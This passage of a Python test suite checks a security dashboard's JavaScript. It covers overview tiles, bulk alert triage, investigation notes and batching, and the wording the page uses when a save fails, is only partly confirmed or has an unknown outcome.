            self.assertEqual(out[mode], {"a": [True, False], "b": False, "c": True, "d": [True, False], "e": True, "f": True, "g": [0, None, "", True],
                                         "h": [0, None, ""]}, mode)
        self.assertEqual([out["switched"], out["blank"]], [["sql", True], False])

    def test_overview_tells_none_from_not_known(self):
        names = ("esc", "jsq", "plural", "stateTag", "ovRow", "ovNote", "ovStale", "ovTile", "ovWait", "ovUtc", "ovOpenCases", "ovInvestigations", "ovVulns", "ovSignins", "savedAlertsNote",
                 "ovAlerts", "shownSev")
        out = self.js("""var currentTab='overview', raw={meta:{incidents:{open:2,incidents:[]},history:{enabled:true}}}, ovBusy=false, ovCases=null, ovExtra={}, ovAt=0, SEVS=[], CHEV='', bad={}, extra={}, sevChip=()=>'';
var alertsReadAt=0, alertsFailed=false, alertsFullFailed=false, alertsFullAt=0, pendingAlertOpen=null, renderOverview=()=>{}, AT={'/api/incidents?compact=1':()=>({enabled:true,incidents:[{id:'a',status:'open',members:[]}]}),'/api/vulns':()=>({scanned:5,summary:{total:7,kev:0,live:0,by_severity:{}},os:{pending:[]}}),
'/api/auth-map?days=7':()=>Object.assign({totals:{remote_ok:0,remote_fail:0,device_ok:0,device_fail:0},events:[],history:true},extra),'/api/ti-exploited':()=>({counts:{affected:1}})};
var fetch=async u=>{ if(bad.all||bad[u]==='net') throw new Error('offline'); return {ok:!bad[u],json:async()=>AT[u]()}; };
""" + self.sources() + "".join(function(self.page, f) for f in names) + """
var say=()=>[ovInvestigations(raw.meta),ovVulns(),ovSignins()].map(h=>h.replace(/<[^>]*>/g,' ')), fresh=()=>{ ovExtra={}; ovSrc={}; }, old=()=>{ for(const s of Object.values(ovSrc)) s.at-=OV_EVERY; };
(async()=>{ const out={}; out.start=say(); bad.all=1; await ovLoad(); out.first=say(); out.due=[ovDue(),(ovAt-=61000,ovDue())]; bad={}; await ovLoad(); out.good=say(); out.calm=(ovAt-=61000,ovDue());
old(); bad.all=1; await ovLoad(); out.stale=say(); bad={'/api/vulns':1}; await ovLoad(); out.one=say(); bad={}; await ovLoad(); out.back=say(); AT['/api/vulns']=()=>({}); old(); await ovLoad(); out.shape=say()[1]; out.parts=[]; AT['/api/vulns']=()=>({scanned:5,summary:{total:7,kev:0,live:0,by_severity:{}},os:{pending:[]}});
for(const [u,i,bad] of [['/api/vulns',1,{scanned:1}],['/api/vulns',1,{scanned:1,summary:{total:0,kev:0},os:{pending:[]}}],['/api/auth-map?days=7',2,{totals:{},events:[]}],['/api/auth-map?days=7',2,{totals:{remote_ok:0,remote_fail:0,device_ok:0},events:[]}],['/api/ti-exploited',1,{counts:{}}]]){ const was=AT[u], K=Object.values(ovSrc);
 AT[u]=()=>({'/api/vulns':{scanned:5,summary:{total:7,kev:3,live:0,by_severity:{}},os:{pending:[]}},'/api/auth-map?days=7':{totals:{remote_ok:41,remote_fail:0,device_ok:0,device_fail:0},events:[]},'/api/ti-exploited':{counts:{affected:9}}})[u]; old(); await ovLoad(); const a=say()[i]; AT[u]=()=>bad; old(); await ovLoad(); const b=say()[i]; AT[u]=was; old(); await ovLoad(); out.parts.push([/last read/.test(a),/last read/.test(b),/7 known|41|\\b9\\b/.test(b)&&b.replace(/<|\\s+/g,' ').length>0,/last read/.test(say()[i])]); }
AT['/api/vulns']=()=>({scanned:null,summary:{},os:{}}); old(); await ovLoad(); out.before=say()[1]; AT['/api/vulns']=()=>({scanned:5,summary:{total:0,kev:0,live:0,by_severity:{}},os:{pending:[],pending_error:'timed out'}}); old(); await ovLoad(); out.updates=say()[1]; AT['/api/vulns']=()=>({scanned:5,summary:{total:0,kev:0,live:0,by_severity:{}},os:{pending:[]}}); old(); await ovLoad(); out.zero=say()[1];
fresh(); extra={read_failed:true}; await ovLoad(); out.unread=say()[2]; fresh(); extra={truncated:true,counted_since:1766000000}; await ovLoad(); out.part=say()[2]; fresh(); extra={history:false}; await ovLoad(); out.off=say()[2]; raw.meta.history.enabled=false; fresh(); out.off2=say()[2];
out.alerts=[ovAlerts([]),(alertsFailed=true,ovAlerts([])),(alertsReadAt=5000,ovAlerts([])),(alertsFailed=false,ovAlerts([]))].map(h=>h.replace(/<[^>]*>/g,' ')); print_(out); })();""")
        for x in out["start"]:
            self.assertIn("Loading…", x)
        for x in out["first"]:
            self.assertIn("Could not be read", x)
            self.assertNotIn("Loading…", x)
        self.assertEqual([out["due"], out["calm"]], [[False, True], False])     # a failed read is repeated after a minute
        for x in out["good"] + out["back"]:
            self.assertNotRegex(x, "last read|ould not be read|Loading")
        self.assertIn("7 known in", re.sub(r"\s+", " ", out["stale"][1]))
        for x in out["stale"]:
            self.assertRegex(x, r"last read \d\d-\d\d \d\d:\d\d UTC. The latest refresh failed")
        self.assertEqual(["last read" in x for x in out["one"]], [False, True, False])
        self.assertIn("last read", out["shape"])                  # an answer without its numbers is not zero
        self.assertEqual(out["parts"], [[False, True, True, False]] * 5)     # the last good numbers stay, and say how old they are
        self.assertIn("first scan runs shortly", out["before"])
        self.assertRegex(out["updates"], r"Updates waiting\s+Could not be checked")
        self.assertRegex(re.sub(r"\s+", " ", out["zero"]), "0 known in.*Updates waiting None")
        self.assertIn("Could not be read", out["unread"])
        self.assertRegex(out["part"], r"counts are partial.*start at 12-17")
        for x in (out["off"], out["off2"]):
            self.assertIn("history is off", x)
            self.assertNotIn("Succeeded", x)
        self.assertEqual(["No active alerts" in x for x in out["alerts"]], [False, False, False, True])
        self.assertIn("Loading saved alerts", out["alerts"][0])
        self.assertIn("could not be read", out["alerts"][1])
        self.assertIn("last read", out["alerts"][2])

    def test_only_what_the_agent_confirmed_counts_as_changed(self):
        out = self.queue("""
var J=d=>Promise.resolve({json:()=>d}), full=()=>{ clearSevFilter(); sent=[]; toasts=[]; histAlerts=many(5001).map(r=>({node_id:r.id,triage_status:'open'})); rows=many(5001); setAlertView('active'); selectAllMatching(); };
var changed=()=>histAlerts.filter(a=>a.triage_status==='investigating').length;
var go=[]; full(); answer=b=>new Promise(r=>go.push(()=>r({json:()=>({ok:true,count:b.ids.length})}))); applyBulk('investigating'); out.during=[changed(),alertSel.size,/Changing 5001 alerts/.test(el('alerts').innerHTML),/bulksel/.test(el('alerts').innerHTML)];
rows=rows.slice(1); renderAlerts(); applyBulk('open'); out.once=[sent.length,alertSel.size]; go[0](); await tick(); go[1](); await tick(); out.all=[sent.map(x=>x[1].ids.length),changed(),alertSel.size,alertSelAll,alertNote];
full(); answer=(b,n)=>n===1?J({ok:true,count:5000}):Promise.reject(new Error('offline')); applyBulk('investigating'); await tick(); out.second=[changed(),[...alertSel].map(id=>histAlerts.find(a=>a.node_id===id).triage_status),alertNote];
full(); answer=()=>J({ok:false,error:'the disk is full'}); applyBulk('investigating'); await tick(); out.refused=[sent.length,changed(),alertSel.size,alertNote];
full(); answer=b=>J({ok:true,count:b.ids.length-1}); applyBulk('investigating'); await tick(); out.short=[changed(),alertSel.size,alertNote];
answer=null; rows=[N('A','low',30)]; histAlerts=[{node_id:'A',triage_status:'investigating'}]; cases=[{id:'k',size:1,members:['A']}]; raw.meta.incidents={incidents:cases}; setAlertView('active'); toggleAlertSel('A',true);
answer=()=>J({ok:false}); sent=[]; applyBulk('closed:Benign'); await closeModalConfirm(); out.kept=sent.map(x=>x[0]); answer=null; sent=[]; applyBulk('closed:Benign'); await closeModalConfirm(); await tick(); out.follows=sent.map(x=>[x[0],x[1].expect]);
answer=()=>J({ok:false,error:'no'}); triageSet('A','open'); out.shown=histAlerts[0].triage_status; await tick(); out.back=[histAlerts[0].triage_status,alertNote]; currentTab='tree'; triageSet('A','open'); await tick(); out.toast=toasts.length;""")
        self.assertEqual(out["during"], [0, 5001, True, False])
        self.assertEqual(out["once"], [1, 5001])                   # the rows are leaving because of this change, and it is sent once
        self.assertEqual(out["all"], [[5000, 1], 5001, 0, False, ""])
        self.assertEqual(out["second"][:2], [5000, ["open"]])
        self.assertIn("did not confirm the change. 5000 alerts of 5001 were changed. 1 alert is not confirmed and still selected.", out["second"][2])
        self.assertEqual(out["refused"], [1, 0, 5001, "The disk is full. 5001 alerts are not confirmed and still selected."])
        self.assertEqual(out["short"][:2], [0, 5001])
        self.assertIn("confirmed 4999 of 5000 alerts", out["short"][2])
        self.assertEqual(out["kept"], ["/api/triage-bulk"])        # an investigation isn't closed over alerts that weren't
        if "incidentsFullyClosedBy(" in function(self.page, "openCloseModal"):
            self.assertEqual(out["follows"], [["/api/triage-bulk", None], ["case", {"k": ["A"]}]])
        self.assertEqual([out["shown"], out["back"], out["toast"]], ["open", ["closed", "No. The alert is shown as it was before."], 1])

    def test_an_investigation_says_when_a_change_was_not_saved(self):
        out = self.queue("""var J=d=>Promise.resolve({json:()=>d}), no=()=>J({ok:false,error:'the disk is full'}), two=()=>{ sent=[]; toasts=[]; incNote=''; clearSevFilter(); rows=[N('A','low',30),N('B','high',87)]; cases=[{id:'k',members:['A']},{id:'l',members:['B']}]; setAlertView('open'); toggleAlertSel('A',true); toggleAlertSel('B',true); };
two(); answer=b=>b.id==='k'?J({ok:true}):no(); applyBulk('inc:remove'); await tick(); out.remove=[[...alertSel],alertNote]; two(); answer=null; applyBulk('inc:remove'); await tick(); out.removed=[alertSel.size,alertNote];
two(); answer=no; incPickIds=['A']; el('incPickSel').value='new'; incPickConfirm(); await tick(); out.add=toasts; const ta=el('incnote_k'); ta.value='what I found'; toasts=[]; incAddNote('k'); await tick(); out.note=[ta.value,toasts]; answer=null; incAddNote('k'); await tick(); out.saved=ta.value;
prompt=()=>'New'; answer=()=>Promise.reject(1); incSetTitle('k'); await tick(); out.title=incNote; incRemoveMember('k','A'); await tick(); out.member=incNote;""")
        self.assertEqual(out["remove"], [["B"], "The disk is full. 1 alert was not removed from its investigation."])
        self.assertEqual(out["removed"], [0, ""])
        self.assertEqual(out["add"], ["The disk is full. Nothing was added."])
        self.assertEqual(out["note"], ["what I found", ["The disk is full. Your note was not saved. It is still in the box."]])
        self.assertEqual(out["saved"], "")
        self.assertEqual([out["title"], out["member"]], ["The agent did not confirm the change. Check the title below.",     # it may have been saved
                                                         "The agent did not confirm the change. Check the alerts below."])

    def test_sending_a_note_or_a_new_investigation_again_adds_it_once(self):
        out = self.queue("""var J=d=>Promise.resolve({json:()=>d}), ta=el('incnote_k'), lost=()=>Promise.reject(1), rids=()=>new Set(sent.map(x=>x[1].rid)).size;
sent=[]; ta.value='seen it'; answer=()=>J({ok:false,error:'the disk is full'}); incAddNote('k'); await tick(); answer=lost; toasts=[]; incAddNote('k'); await tick(); out.lost=[ta.value,[...toasts]]; answer=null; incAddNote('k'); incAddNote('k'); await tick(); out.same=[sent.length,rids(),ta.value];
ta.value='seen it'; incAddNote('k'); await tick(); out.again=rids(); ta.value='one'; answer=lost; incAddNote('k'); await tick(); ta.value='two'; incAddNote('k'); await tick(); out.edited=rids();
answer=()=>{ ta.value='typed meanwhile'; return J({ok:true}); }; incAddNote('k'); await tick(); out.typed=ta.value;
var pick=()=>{ incPickBulk=false; incPickIds=['A']; el('incPickSel').value='new'; incPickConfirm(); }; sent=[]; toasts=[]; answer=lost; pick(); await tick(); answer=null; pick(); await tick(); out.made=[sent.length,rids(),toasts[0]]; pick(); await tick(); out.another=rids();
el('incPickSel').value='k'; incPickIds=['A']; incPickConfirm(); await tick(); out.existing=sent.pop()[1].rid===undefined;""")
        self.assertEqual(out["lost"], ["seen it", ["The agent did not confirm the change. Your note is still in the box. If you save it again, it will not be added twice."]])
        self.assertEqual(out["same"], [4, 1, ""])
        self.assertEqual([out["again"], out["edited"], out["typed"]], [2, 4, "typed meanwhile"])
        self.assertEqual(out["made"], [2, 1, "The agent did not confirm the change. Check the investigation before you try again."])
        self.assertEqual([out["another"], out["existing"]], [2, True])

    def test_a_change_of_unknown_fate_is_not_called_unsaved(self):
        out = self.queue("""var J=d=>Promise.resolve({ok:false,status:503,json:()=>d}), ta=el('incnote_k'), rids=()=>new Set(sent.map(x=>x[1].rid)).size, why="Scouter couldn't confirm whether this was saved.";
prompt=()=>'New'; for(const uncertain of [true,false]){ const o=out[uncertain?'unknown':'refused']={}; answer=()=>J(uncertain?{ok:false,uncertain,error:why}:{ok:false,error:'the disk is full'}); sent=[]; toasts=[]; incNote='';
ta.value='seen it'; incAddNote('k'); await tick(); incAddNote('k'); await tick(); o.note=[ta.value,rids(),toasts[0]]; toasts=[]; sent=[];
var pick=()=>{ incPickBulk=false; incPickIds=['A']; el('incPickSel').value='new'; incPickConfirm(); }; pick(); await tick(); pick(); await tick(); o.made=[rids(),toasts[0]];
incSetTitle('k'); await tick(); o.title=incNote; incRemoveMember('k','A'); await tick(); o.member=incNote;
clearSevFilter(); rows=[N('A','low',30)]; cases=[{id:'k',members:['A']}]; setAlertView('open'); clearAlertSel(); toggleAlertSel('A',true); applyBulk('inc:remove'); await tick(); o.bulk=alertNote; clearAlertSel(); }""")
        why = "Scouter couldn't confirm whether this was saved."
        self.assertEqual(out["unknown"], {"note": ["seen it", 1, why + " Your note is still in the box. If you save it again, it will not be added twice."],
                                          "made": [1, why + " Check the investigation before you try again."], "title": why + " Check the title below.",
                                          "member": why + " Check the alerts below.", "bulk": why + " 1 alert may not have been removed from its investigation."})
        self.assertEqual(out["refused"], {"note": ["seen it", 1, "The disk is full. Your note was not saved. It is still in the box."],
                                          "made": [1, "The disk is full. Nothing was added."], "title": "The disk is full. The title was not changed.",
                                          "member": "The disk is full. The alert was not removed.", "bulk": "The disk is full. 1 alert was not removed from its investigation."})

    def test_a_case_that_cannot_be_read_is_not_called_gone(self):
        out = self.js(self.PRINT + """
var incSel=new Set(), currentTab='incidents', incNote='', lastIncidents=[], refreshNow=()=>{}, renderIncidents=()=>{}, reply, fetch=async()=>({json:async()=>Object.assign({ok:true,count:1},reply)});
""" + self.sending() + function(self.page, "plural") + function(self.page, "setIncidentsStatus") + """
(async()=>{ const said=[]; for(reply of [{missing:1,unread:0},{missing:1,unread:1},{missing:2,unread:1},{missing:1}]){ incNote=''; await setIncidentsStatus(['A','B','C'].slice(0,1+reply.missing),'closed',null,null,false,{}); said.push(incNote); }
print_({said}); })().catch(e=>print_({error:String(e&&e.stack||e)}));""")
        self.assertNotIn("error", out)
        gone, unread = "1 no longer exists.", "1 can't be read right now."
        self.assertEqual(out["said"], ["1 investigation of %d changed. %s" % x for x in ((2, gone), (2, unread), (3, gone + " " + unread), (2, gone))])

    def test_partial_second_batch_counts_every_confirmed_change(self):
        out = self.js(self.PRINT + self.sending() + function(self.page, "plural") + function(self.page, "setIncidentsStatus") + """
var ids=Array.from({length:10003},(_,i)=>String(i)), replies, sizes, incSel, currentTab='incidents', incNote='', lastIncidents=[], refreshNow=()=>{}, renderIncidents=()=>{};
var fetch=async(url,opts)=>{ sizes.push(JSON.parse(opts.body).ids.length); return {json:async()=>replies.shift()}; };
(async()=>{ const out=[]; for(const [n,...r] of [[5002,{ok:true,count:5000},{ok:true,count:1,missing:1,unread:1}],[5002,{ok:true,count:5000},{ok:true,count:0,missing:2,unread:0}],
[5002,{ok:true,count:5000},{ok:false,error:'the disk is full',count:1}],[5002,{ok:true,count:5000},{ok:false,uncertain:true,error:'not sure',count:1}],[3,{ok:true,count:2,missing:1,unread:0}],[5002,{ok:true,count:5000},{ok:true,count:2}],
[5002,{ok:true,count:4999,missing:1,unread:1}],[10001,{ok:true,count:5000},{ok:true,count:4999,missing:1,unread:1}],[10002,{ok:true,count:5000},{ok:true,count:5000},{ok:true,count:1,missing:1,unread:1}],
[5001,{ok:true,count:4990,missing:10,unread:3}],[5002,{ok:false,error:'the disk is full'}],[5001,{ok:false,uncertain:true,error:'not sure'}],[10003,{ok:true,count:5000},{ok:false,error:'the disk is full'}],
[5002,{ok:false,changed:['7']}],[10002,{ok:true,count:5000},{ok:false,changed:['7']}],[1,{ok:true,count:0,missing:1,unread:0}],[1,{ok:true,count:0,missing:1,unread:1}]]){
replies=r; sizes=[]; incNote=''; incSel=new Set(ids.slice(0,n)); await setIncidentsStatus(ids.slice(0,n),'open',null,null,false,{}); out.push([sizes,incNote,incSel.size]); }
print_({out}); })().catch(e=>print_({error:String(e&&e.stack||e)}));""")
        self.assertNotIn("error", out)
        two, full, unread = [5000, 2], [5000, 5000], "1 can't be read right now."
        self.assertEqual(out["out"], [
            [two, "5001 investigations of 5002 changed. " + unread, 2],
            [two, "5000 investigations of 5002 changed. 2 no longer exist.", 2],
            [two, "The disk is full. 5000 investigations of 5002 changed.", 2],
            [two, "Not sure. 5000 investigations of 5002 changed.", 2],
            [[3], "2 investigations of 3 changed. 1 no longer exists.", 3],
            [two, "", 0],
            [[5000], "4999 investigations of 5002 changed. " + unread + " 2 investigations were not sent.", 5002],
            [full, "9999 investigations of 10001 changed. " + unread + " 1 investigation was not sent.", 5001],
            [full + [2], "10001 investigations of 10002 changed. " + unread, 2],
            [[5000], "4990 investigations of 5001 changed. 7 no longer exist. 3 can't be read right now. 1 investigation was not sent.", 5001],
            [[5000], "The disk is full. 2 investigations were not sent.", 5002],
            [[5000], "Not sure. 1 investigation was not sent.", 5001],
            [full, "The disk is full. 5000 investigations of 10003 changed. 3 investigations were not sent.", 5003],
            [[5000], "#? gained alerts just before the change was saved. The 5002 left were not changed. Check and choose again.", 5002],
            [full, "#? gained alerts just before the change was saved. 5000 investigations of 10002 changed. The 5002 left were not changed. Check and choose again.", 5002],
            [[1], "0 investigations of 1 changed. 1 no longer exists.", 1],
            [[1], "0 investigations of 1 changed. " + unread, 1]])

    def test_a_note_being_written_survives_the_list_being_drawn_again(self):
        names = ("incAddNote", "sendId", "askAgent", "incKeepDrafts", "incPutCaret", "renderIncidents", "incidentCard", "esc", "jsq", "cap", "plural", "triageIncSelectHTML",
                 "stateTag", "sentence")
        let = "".join(re.search(r"^let %s=.*$" % n, self.page, re.M).group(0) + "\n" for n in ("incOpenSet", "incCaret") if re.search(r"^let %s=" % n, self.page, re.M))
        out = self.js(self.PRINT + self.WAIT + """
var SEV_COLOR={}, incAlone=new Set(), incShowN=100, incSel=new Set(), incSeq=0, incFocus=null, incNote='', showClosedInc=false, lastIncidents=[], lastIncShownIds=[], sendIds={}, toasts=[], incSelRefresh=()=>{},
incBulkBarHTML=()=>'', pageHead=()=>'', casePlanHTML=()=>'', sevChip=()=>'', toastShow=(a,b)=>toasts.push(b), openIncidents=()=>{};
var notes={}, down=false, wait=null, cases=['k','l'], html='', boxes={}, wiped=0;          // drawing the list makes new boxes, as a browser does
var box={ querySelectorAll:()=>[], set innerHTML(h){ html=h; if(/Loading/.test(h)) wiped++; boxes={}; document.activeElement=null;
  for(const m of h.matchAll(/<textarea id="incnote_(\\w+)"[^>]*>([^<]*)</g)) boxes['incnote_'+m[1]]={value:m[2].replace(/&lt;/g,'<').replace(/&gt;/g,'>').replace(/&quot;/g,'"').replace(/&amp;/g,'&'),focus(){document.activeElement=this},setSelectionRange(a,b){this.selectionStart=a;this.selectionEnd=b}}; } };
var document={activeElement:null,getElementById:id=>id==='incidents'?box:boxes[id]||null}, ta=id=>document.getElementById('incnote_'+id);
var list=()=>({json:()=>({enabled:true,incidents:cases.map(id=>({id,size:0,status:'open',notes:(notes[id]||[]).map(text=>({text,ts:1}))}))})});
var fetch=(u,o)=>{ if(u.includes('incident-note')) return new Promise(r=>{ const b=JSON.parse(o.body); wait=ok=>{ if(ok) (notes[b.id]=notes[b.id]||[]).push(b.text); r({json:()=>ok?{ok}:{ok,error:'the disk is full'}}); }; }); return down?Promise.reject(1):Promise.resolve(list()); };
""" + re.search(r"^const incDrafts=.*$", self.page, re.M).group(0).split(" let ")[0] + "\nvar incCaret=null;\n" + self.limits() + let.replace("let ", "var ") + "".join(function(self.page, n) for n in names) + """
var count=t=>html.split(t).length-1;
(async()=>{ const out={}; renderIncidents(); await tick(); out.first=wiped;
const old=ta('k'); old.value='first'; ta('l').value='another <b> "draft" & more'; incAddNote('k'); old.value='typed meanwhile'; old.focus(); old.setSelectionRange(3,5); wait(true); await tick();
out.kept=[ta('k')!==old,ta('k').value,ta('l').value,count('first'),document.activeElement===ta('k'),ta('k').selectionStart,ta('k').selectionEnd,wiped];
renderIncidents(); ta('k').value='typed while it loads'; await tick(); out.loading=ta('k').value;
incAddNote('k'); wait(false); await tick(); out.refused=[ta('k').value,notes.k.length]; incAddNote('k'); wait(true); await tick(); out.saved=[ta('k').value,ta('l').value,notes.k.length];
down=true; renderIncidents(); await tick(); out.down=ta('l'); down=false; renderIncidents(); await tick(); out.back=ta('l').value;
down=true; ta('k').value='a'; renderIncidents(); ta('k').value='typed as it failed'; await tick(); down=false; renderIncidents(); await tick(); out.failing=ta('k').value;
incAddNote('k'); down=true; renderIncidents(); await tick(); down=false; wait(true); await tick(); out.unseen=ta('k').value;
cases=['k']; renderIncidents(); await tick(); cases=['k','l']; renderIncidents(); await tick(); out.hidden=ta('l').value;
ta('l').value=''; renderIncidents(); await tick(); out.cleared=ta('l').value; print_(out); })().catch(e=>print_(String(e)));""")
        self.assertEqual(out, {"first": 1, "kept": [True, "typed meanwhile", 'another <b> "draft" & more', 1, True, 3, 5, 1], "loading": "typed while it loads",
                               "refused": ["typed while it loads", 1], "saved": ["", 'another <b> "draft" & more', 2], "down": None,
                               "back": 'another <b> "draft" & more', "hidden": 'another <b> "draft" & more', "cleared": "",
                               "failing": "typed as it failed", "unseen": ""})

    def test_large_changes_are_split_by_number_and_by_size(self):
        out = self.js(self.PRINT + self.sending() + """var n=(k,l)=>bulkParts(Array.from({length:k},(_,i)=>i+'x'.repeat(l)),id=>id.length).map(p=>p.length);
print_([n(0,1),n(4999,1),n(5000,1),n(5001,1),n(3,2000000),n(4,1000000),bulkParts(['a','a','b'],()=>1)]);""")
        self.assertEqual(out, [[], [4999], [5000], [5000, 1], [1, 1, 1], [2, 2], [["a", "b"]]])

    def test_one_investigation_is_checked_like_several(self):
        out = self.js(self.PRINT + self.WAIT + """
var incSel=new Set(['other']), currentTab='incidents', incNote='', lastIncidents=[], lastIncShownIds=['k'], sent=[], live=[], joins=null, closing=null, painted=0, refreshNow=()=>{}, renderIncidents=()=>{ painted++; }, toastShow=(t,x)=>{ incNote=x; }, openCloseModal=t=>{ closing=t; };
var K=(...m)=>({id:'k',case_no:7,status:'open',members:m}), fetch=(u,o)=>{ if(!o||o.method!=='POST') return Promise.resolve({json:()=>({incidents:live})});
 const b=JSON.parse(o.body); if(joins) live=[K(...joins)]; const grown=live.some(c=>b.expect[c.id]&&c.members.some(m=>!b.expect[c.id].includes(m))); if(!grown) sent.push(b); return Promise.resolve({json:()=>grown?{ok:false,changed:['k']}:{ok:true,count:b.ids.length}}); };
""" + self.sending() + "var " + re.search(r"^const (incAlone=new Set\(\);)", self.page, re.M).group(1) + "\n"
                      + "".join(function(self.page, f) for f in ("plural", "incRecheck", "setIncidentsStatus", "triageIncChange")) + """
(async()=>{ const out={}; const start=()=>{ lastIncidents=[K('a')]; live=[K('a')]; joins=null; sent=[]; incNote=''; };
for(const st of ['open','investigating']){ const o=out[st]={}; start(); await triageIncChange('k',st); await tick(); o.plain=[sent.map(b=>[b.cascade,b.expect]),incNote];
start(); live=[K('a','b')]; await triageIncChange('k',st); await tick(); o.before=[sent.length,incNote]; await triageIncChange('k',st); await tick(); o.second=sent.map(b=>b.expect.k);
start(); joins=['a','c']; await triageIncChange('k',st); await tick(); o.between=[sent.length,incNote]; incAlone.add('k'); start(); joins=['a','c']; live=[K('a','b')]; await triageIncChange('k',st); await tick(); o.alone=[sent.map(b=>[b.cascade,b.expect]),incNote]; incAlone.clear(); }
start(); live=[Object.assign(K('a'),{status:'closed'})]; await triageIncChange('k','investigating'); out.closed=[sent.length,incNote]; start(); triageIncChange('k','closed:Benign'); incAlone.add('k'); out.dialog=[closing.cascade,(triageIncChange('k','closed:Benign'),closing.cascade)]; out.other=[...incSel];
start(); fetch=()=>Promise.reject(1); incAlone.clear(); await triageIncChange('k','open'); out.offline=incNote; print_(out); })().catch(e=>print_({error:String(e&&e.stack||e)}));""")
        self.assertNotIn("error", out)
        for st in ("open", "investigating"):
            o = out[st]
            self.assertEqual(o["plain"], [[[True, {"k": ["a"]}]], ""])
            self.assertEqual(o["before"][0], 0)
            self.assertIn("#7 (+1). Nothing was changed.", o["before"][1])
            self.assertEqual(o["second"], [["a", "b"]])
            self.assertEqual(o["between"][0], 0)
            self.assertIn("#7 gained alerts just before the change was saved. It was not changed.", o["between"][1])
            self.assertEqual(o["alone"], [[[False, {}]], ""])      # its alerts are left alone, so new ones don't matter
        self.assertEqual(out["closed"][0], 0)
        self.assertEqual([out["dialog"], out["other"]], [[True, False], ["other"]])
        self.assertIn("nothing was changed", out["offline"])
        self.assertNotIn("apply closure to", self.page)            # the box covers every status, and says so

    def choices(self, script):
        """The page's own code for changing investigations, over an agent that answers only when the test says so.
        reads and writes are the requests waiting for an answer, sent is what reached the agent, and now is what it has."""
        out = self.js(self.PRINT + self.WAIT + """
var els={}, el=id=>els[id]||(els[id]={id,style:{display:'none'},value:'',focus(){},setSelectionRange(){}}), document={getElementById:el}, setTimeout=()=>{};
var incSel=new Set(), incBulkCascade=true, currentTab='incidents', incNote='', toasts=[], refreshNow=()=>{}, renderIncidents=()=>{ drawn++; }, drawn=0, toastShow=(t,x)=>toasts.push(x), aiLoggedAnalysis=()=>'';
var closePending=null, closeChecking=false, raw={meta:{}}, R=new Map(), histIndex=new Map(), renderAlerts=()=>{}, pruneAlertSel=()=>{}, triageSet=async()=>true, triageSetMany=async()=>true, bulkCheck=ids=>({text:'',keep:ids});
var K=(id,...m)=>({id,case_no:id,status:'open',members:m}), now={k:K('k','a'),m:K('m','b'),u:K('u','c')}, copy=()=>JSON.parse(JSON.stringify(Object.values(now)));
var lastIncidents=copy(), lastIncShownIds=['k','m','u'], reads=[], writes=[], sent=[], bodies=[];
var fetch=(u,o)=>{ if(!o||o.method!=='POST') return new Promise((ok,no)=>{ const seen=copy(); reads.push({ai:/ai-analysis/.test(u),ok:()=>ok({json:()=>({incidents:seen})}),no}); });
  const b=JSON.parse(o.body); bodies.push(b); sent.push(b.ids.join()+' '+b.status+(b.note?' '+b.note:''));
  return new Promise((ok,no)=>writes.push({ok:()=>{ const grown=b.ids.filter(i=>b.expect[i]&&now[i].members.some(x=>!b.expect[i].includes(x))); if(!grown.length) for(const i of b.ids) if(now[i]) now[i].status=b.status;
    ok({json:()=>grown.length?{ok:false,changed:grown}:{ok:true,count:b.ids.length}}); },say:d=>ok({json:()=>d}),no})); };
""" + self.sending() + "var " + re.search(r"^const (incAlone=new Set\(\);)", self.page, re.M).group(1) + "\n"
                      + "".join(function(self.page, f) for f in ("esc", "plural", "incRecheck", "applyIncBulk", "setIncidentsStatus", "triageIncChange", "openCloseModal", "closeModalCancel",
                                                                "closeNotice", "closeDone", "closeModalConfirm") + (("incidentsFullyClosedBy", "memberClosed") if "function incidentsFullyClosedBy(" in self.page else ()))
                      + """
var pick=(id,v)=>{ triageIncChange(id,v); return tick(); }, bulk=(ids,v)=>{ incSel=new Set(ids); applyIncBulk(v); return tick(); }, read=async i=>{ reads.splice(i||0,1)[0].ok(); await tick(); }, wrote=async()=>{ writes.shift().ok(); await tick(); };
var confirm_=(note)=>{ el('closeNote').value=note; closeModalConfirm(); return tick(); }, dialog=()=>[el('closeModal').style.display,el('closeNote').value,el('closeChanged').textContent];
(async()=>{ const out={};
""" + script + """
out.left=[reads.length,writes.length,incBusy.size]; print_(out); })().catch(e=>print_({error:String(e&&e.stack||e)}));""")
        self.assertNotIn("error", out)
        self.assertEqual(out.pop("left"), [0, 0, 0])               # nothing was asked for and then forgotten
        return out

    def test_the_last_status_chosen_is_the_one_that_stays(self):
        out = self.choices("await pick('k','investigating'); await pick('k','open'); await read(1); await wrote(); await read(); out.end=[sent,now.k.status,incNote];")
        self.assertEqual(out["end"], [["k open"], "open", ""])                        # the earlier check came back last
        out = self.choices("await pick('k','investigating'); await pick('k','open'); await read(); out.early=sent.length; await read(); await wrote(); out.end=[sent,now.k.status];")
        self.assertEqual((out["early"], out["end"]), (0, [["k open"], "open"]))
        out = self.choices("await pick('k','investigating'); await pick('k','open'); reads.splice(0,1)[0].no(1); await tick(); out.note=incNote; await read(); await wrote(); out.end=[sent,incNote];")
        self.assertEqual((out["note"], out["end"]), ("", [["k open"], ""]))           # the earlier one failed, but it isn't wanted any more

        for first, then in (("pick('k'", "pick('k'"), ("bulk(['k','m']", "bulk(['k','m']")):
            out = self.choices("now.k.members.push('n'); await %s,'investigating'); now.k.members.pop(); await %s,'open'); await read(); out.note=[incNote,sent.length]; await read(); await wrote(); out.end=[sent.length,now.k.status];" % (first, then))
            self.assertEqual((out["note"], out["end"]), (["", 0], [1, "open"]))       # what the earlier check found is no longer of interest
        out = self.choices("await bulk(['k','m'],'investigating'); await bulk(['k','m'],'open'); reads.shift().no(1); await tick(); out.said=toasts.slice(); await read(); await wrote(); out.end=sent;")
        self.assertEqual(out, {"said": [], "end": ["k,m open"]})

    def test_a_change_on_its_way_is_answered_before_the_next_is_checked_and_sent(self):
        out = self.choices("""await pick('k','investigating'); await read(); await pick('k','open'); out.waits=[sent.length,reads.length];
await pick('u','investigating'); await read(); out.others=sent.slice(); await wrote(); out.asked=reads.length; await read(); await wrote(); await wrote(); out.end=[sent,now.k.status,now.u.status];""")
        self.assertEqual((out["waits"], out["others"], out["asked"]), ([1, 0], ["k investigating", "u investigating"], 1))
        self.assertEqual(out["end"], [["k investigating", "u investigating", "k open"], "open", "investigating"])
        out = self.choices("""await pick('k','investigating'); await read(); await pick('k','open'); await wrote(); now.k.members.push('new'); reads=[]; await pick('k','open'); await read(); out.end=[sent,incNote];""")
        self.assertEqual(out["end"][0], ["k investigating"])                          # an alert joined meanwhile, so the reader is asked again
        self.assertIn("#k (+1). Nothing was changed.", out["end"][1])
